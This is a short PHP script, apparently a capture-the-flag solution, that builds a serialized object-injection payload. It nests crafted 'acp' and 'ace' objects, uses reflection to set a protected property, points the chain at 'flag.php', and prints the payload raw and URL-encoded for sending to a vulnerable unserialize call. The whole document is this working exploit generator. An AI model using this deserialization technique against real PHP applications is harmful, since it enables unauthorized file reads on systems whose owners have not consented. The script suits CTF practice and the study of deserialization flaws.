<?php
// 生成正确的 payload
class acp { protected $cinder; public $neutron; public $nova; }
class ace { public $filename; public $openstack; public $docker; }

$std = new stdClass();
$std->nova = null;

$ace = new ace();
$ace->filename = "flag.php";
$ace->openstack = null;
$ace->docker = serialize($std);

$acp = new acp();
$ref = new ReflectionProperty('acp', 'cinder');
$ref->setAccessible(true);
$ref->setValue($acp, $ace);

$payload = serialize($acp);
echo "Payload: " . $payload . "\n";
echo "URL Encoded: " . urlencode($payload);
?>